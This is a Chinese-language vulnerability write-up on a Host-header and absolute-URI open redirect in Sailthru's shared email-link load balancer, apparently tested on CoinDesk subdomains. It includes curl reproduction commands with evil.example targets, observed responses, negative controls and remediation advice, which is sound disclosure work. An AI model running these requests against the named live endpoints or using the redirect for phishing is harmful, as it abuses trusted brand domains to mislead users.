# Sailthru 共享 link NLB：根路径 302 目标由 Host 头 / 请求行绝对 URI 决定（Host Header Injection → Open Redirect）

## 一、结论
品牌邮件点击/vanity 子域（本例 `link2.<brand>`、`link.consensus.<brand>`、`link.local.<brand>`、`link.staging.<brand>`）
CNAME 到 Sailthru 共享点击/链路 NLB（`haproxy-prod-link-nlb-*.elb.us-east-1.amazonaws.com`，实测 IP 3.222.82.214 等三节点）。
该 NLB 的 nginx 默认 vhost 在根路径把请求 `302` 到 `http://<请求 Host 的注册域>`，即跳转目标完全由
**Host 头**或 **HTTP 请求行中的 absolute-form URI** 决定。

- 性质：Host 头注入型开放重定向（HTTP 协议层 Host/absolute-URI 处理缺陷）。
- 触发条件：请求方必须能改写 Host 头，或以绝对 URI 形态发起请求（HTTP 代理、绝对 URI 形态抓取器/预览器）。
  普通浏览器访问 `https://link2.<brand>/` 时 Host 即 URL 主机，**不可注入** → 不构成浏览器可点击的开放重定向。
- 与参数型入口的区别：`/click/{bid}/{base64url(dest)}` 是另一条独立代码路径（base64 段直接决定 Location，
  无需改 Host，见关联条目），本条的利用面是根路径的 Host 拼装。

## 二、前置与铁律
1. 目标子域可达；能解析到共享 ELB（或已知任一 ELB 节点 IP）。
2. curl 每次 `--noproxy '*'`；用 `--resolve <host>:443:<elb_ip>` 固定节点，**SNI/URL 保持真实域名**。
3. 需要 HTTP/1.1（`--http1.1`）才能使用 absolute-form 请求行。
4. 验证目标域名用 `.example` 保留域，不要指向真实第三方。

## 三、复现命令
```bash
H=link2.<brand>; IP=<elb_ip>
CUT="curl -sk --http1.1 --noproxy '*' --resolve $H:443:$IP -D - -o /dev/null"

# 0) 基线：应 302 到注册根域（证明默认跳转存在）
$CUT "https://$H/"
# HTTP/1.1 302 Found
# server: nginx
# location: http://<brand>

# 1) Host 头注入
$CUT -H 'Host: evil.example' "https://$H/"
# HTTP/1.1 302 Found
# location: http://evil.example

# 2) 仅用绝对 URI（Host 保持合法）——证明不限于改 Host 头
$CUT --request-target 'http://evil.example/phish' -H "Host: $H" "https://$H/"
# HTTP/1.1 302 Found
# location: http://evil.example

# 3) 明文同样成立（无 TLS 阻断、无 HSTS）
curl -s --http1.1 --noproxy '*' --request-target 'http://evil.example/phish' \
     -H "Host: $H" -D - -o /dev/null "http://$H/"
```

## 四、判据与实测边界（CoinDesk 案例，四台子域一致）
| 观测 | 结果 |
|---|---|
| 基线 `GET /` | 302 `location: http://<注册根域>` |
| `Host: evil.example` | 302 `location: http://evil.example` |
| absolute-form `http://evil.example/phish` + 合法 Host | 302 `location: http://evil.example` |
| 明文 HTTP :80 | 与 443 行为一致，Location 恒为 `http://`（无 HSTS） |
| 多级 Host（`foo.bar.com` / `x.y.z.example.net`） | 只取注册域（`bar.com` / `example.net`） |
| `Host: evil.example:8080` | `http://evil.example:8080`（端口保留） |
| `X-Forwarded-Host` / `X-Original-Host` / `X-Forwarded-Server` / `Forwarded` | **不改变 Location**（排除"任意头都能注入"） |
| 根路径 query（`url/u/redirect/redirect_uri/next/return_to/r`） | 全部被忽略，仍 302 根域 |
| 缓存投毒（先 Host: evil 再合法 Host 同路径） | 两次分别回各自 Location，响应无 `Age`/`x-cache`/`Via` → 无缓存 |
| Host 内 CRLF / `%0d%0a` | nginx 丢弃/编码保留，不构成响应头注入 |
| 302 响应 Set-Cookie | 无 → 无 Cookie 注入面 |
| TLS | 证书回落 `CN=cb.sailthru.com`（SAN 仅 cb.sailthru.com / link.sailthru.com）；ELB 在线 → **不是子域接管** |

## 五、影响与利用形态
- 残余风险（低-中）：在代理/预览器链路或社会工程场景中，可借用 `*.<brand>` 域名可信度完成到任意外部域的 302；
  因响应无 Cookie、无缓存、无脚本落地，不能升级为会话劫持/缓存投毒/响应拆分。
- 伴随的管理面异常：部分 link 子域（如 link.local / link.staging）的 Let's Encrypt 证书停发并回落到
  Sailthru 通用 vhost，说明这些域名在 Sailthru 侧已不再作为品牌链接域管理，属遗留资产。

## 六、失败/误判的常见原因
1. **走平台代理** → 拿到代理页或改写响应，基线就不是 302 根域；必须 `--noproxy '*'` 直连。
2. 用 HTTP/2 发绝对 URI → absolute-form 不成立，只有 Host 头形态有效。
3. 只测了 Host 头就报"浏览器可点开放重定向" → 需明确写出触发前提（客户端可控 Host/代理）。
4. 没做 `X-Forwarded-Host` 阴性对照 → 容易误判成"任意头都能注入"。
5. 把 TLS 证书不匹配当子域接管 → 必须确认 ELB 在线、有响应。

## 七、修复建议
1. 由 Sailthru/Marigold 侧为该 link 域配置精确 `server_name`，根路径返回固定站点 URL，禁止用 Host 拼装 302 目标。
2. 已不用于邮件点击跟踪的子域直接从 DNS 移除 CNAME（证书已过期 + 通用 vhost 回落是明显信号）。
3. link 域统一启用 HSTS，避免 `http://` 明文跳转被中间人利用。

## 关联条目
- `sailthru-点击跟踪域-click-bid-base64url-dest-无签名校验-品牌域开放重`（/click/{bid}/{base64url(dest)} 参数型开放重定向，浏览器可直接触发）
- `开放重定向-host-头注入的-可利用性判定矩阵-七条升级路径的判据与命令`（通用判定矩阵）